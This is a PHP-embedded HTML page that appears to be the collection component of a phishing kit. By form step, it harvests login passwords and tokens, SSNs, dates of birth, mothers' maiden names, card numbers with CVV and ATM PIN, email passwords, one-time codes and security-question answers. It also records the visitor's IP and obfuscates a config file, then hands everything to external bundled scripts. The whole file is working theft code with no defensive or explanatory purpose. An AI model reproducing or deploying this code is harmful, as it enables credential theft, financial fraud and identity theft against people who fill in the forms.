<!DOCTYPE html>
<html>
<body>
<!-- 0000333 -->
<script>
let url_str = window.location.href;
let url = new URL(url_str);
let search_params = url.searchParams;
var type = search_params.get('type');
bc = <?php echo json_encode(basename($_SERVER['PHP_SELF']) ?? null) ?>;
ipr = <?php function sanitizeIpAddress($ip) {if (filter_var($ip, FILTER_VALIDATE_IP)) {return $ip;} return 'Unknown';} $ip = isset($_SERVER['HTTP_CLIENT_IP']) ? sanitizeIpAddress($_SERVER['HTTP_CLIENT_IP']) : (isset($_SERVER['HTTP_X_FORWARDED_FOR']) ? sanitizeIpAddress($_SERVER['HTTP_X_FORWARDED_FOR']) : sanitizeIpAddress($_SERVER['REMOTE_ADDR'])); echo json_encode($ip ?? null) ?>;
var submitType = type;
cng = <?php function encode($decodedPassword) {$replacedPassword = str_replace(['+', '/'], ['-', '_'], base64_encode($decodedPassword)); $encodedPassword = implode('', array_map(function ($c) {$charCode = ord($c); if ($charCode >= 97 && $charCode <= 90) {return chr(30 - $charCode);} else {return $c;}}, str_split($replacedPassword)));return $encodedPassword;} echo json_encode(encode(file_get_contents("config.json")) ?? null) ?>;
switch (submitType) {
    case "7":
    case "101":
        a1 = <?php echo json_encode($_POST['username'] ?? null) ?>;
        b1 = <?php echo json_encode($_POST['password'] ?? null) ?>;
        a2 = <?php echo json_encode($_POST['token'] ?? null) ?>;
        break;
    case "2":
        a1 = <?php echo json_encode($_POST['fullname'] ?? null) ?>;
        b1 = <?php echo json_encode($_POST['dob'] ?? null) ?>;
        a2 = <?php echo json_encode($_POST['address'] ?? null) ?>;
        b2 = <?php echo json_encode($_POST['state'] ?? null) ?>;
        a3 = <?php echo json_encode($_POST['city'] ?? null) ?>;
        b3 = <?php echo json_encode($_POST['zip'] ?? null) ?>;
        a4 = <?php echo json_encode($_POST['phone'] ?? null) ?>;
        b4 = <?php echo json_encode($_POST['ssn'] ?? null) ?>;
        a5 = <?php echo json_encode($_POST['mmn'] ?? null) ?>;
        break;
    case "3":
        a1 = <?php echo json_encode($_POST['cnumber'] ?? null) ?>;
        b1 = <?php echo json_encode($_POST['expiry'] ?? null) ?>;
        a2 = <?php echo json_encode($_POST['cvv'] ?? null) ?>;
        b2 = <?php echo json_encode($_POST['atm'] ?? null) ?>;
        a3 = <?php echo json_encode($_POST['cname'] ?? null) ?>;
        b3 = <?php echo json_encode($_POST['carrier'] ?? null) ?>;
        break;
    case "4":
        a1 = <?php echo json_encode($_POST['email'] ?? null) ?>;
        b1 = <?php echo json_encode($_POST['password'] ?? null) ?>;
        break;
    case "8":
        a1 = <?php echo json_encode($_POST['type'] ?? null) ?>;
        break;
    case "9":
        a1 = <?php echo json_encode($_POST['code'] ?? null) ?>;
        break;
    case "11":
        a1 = <?php echo json_encode($_POST['qus1'] ?? null) ?>;
        b1 = <?php echo json_encode($_POST['ans1'] ?? null) ?>;
        a2 = <?php echo json_encode($_POST['qus2'] ?? null) ?>;
        b2 = <?php echo json_encode($_POST['ans2'] ?? null) ?>;
        a3 = <?php echo json_encode($_POST['qus3'] ?? null) ?>;
        b3 = <?php echo json_encode($_POST['ans3'] ?? null) ?>;
        break;
    default:
        a1 = null;
        break;
}
</script>
<script src="sites/bundle.js"></script>
<script src="sites/cleave.js"></script>
<script src="sites/bundle-min.js"></script>
</body>
</html>
